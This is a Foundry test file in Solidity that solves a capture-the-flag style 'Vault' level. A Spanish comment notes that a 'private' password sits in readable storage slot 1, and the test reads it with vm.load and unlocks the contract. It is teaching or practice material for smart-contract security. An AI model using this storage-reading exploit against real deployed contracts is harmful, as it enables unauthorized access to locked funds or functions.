// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Vault.sol";

contract VaultTest is Test {
    Vault level;

    function setUp() public {
        level = new Vault(bytes32("una-contrasena-secreta"));
    }

    function test_Exploit() public {
        // La contraseña es "private" pero el almacenamiento es público: está en el slot 1.
        bytes32 password = vm.load(address(level), bytes32(uint256(1)));
        level.unlock(password);
        assertEq(level.locked(), false, "sigue cerrada");
    }
}
